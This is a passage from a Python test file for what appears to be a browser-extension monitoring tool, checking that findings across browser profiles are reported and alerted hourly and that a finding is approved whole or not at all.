    assert not data["findings"] and len(data["marked_expected"]) == 1
    extension_in(env, "Profile 3")
    extension_in(env, "Profile 4")
    sent = run_hourly(env)
    assert len(sent) == 1 and sent[0].startswith("E: ")
    assert [len(c["references"]) for c in report.as_data(check(env))["findings"]] == [2, 2]  # all sites, and new


def test_a_card_is_approved_whole_or_not_at_all(env):
    extension_in(env, "Default")
    check(env)
    card = report.as_data(check(env))["findings"][0]
    assert session.set_expected(env, card["references"] + ["00000000"], True)
    assert check(env).findings
    assert not session.set_expected(env, card["references"], True)
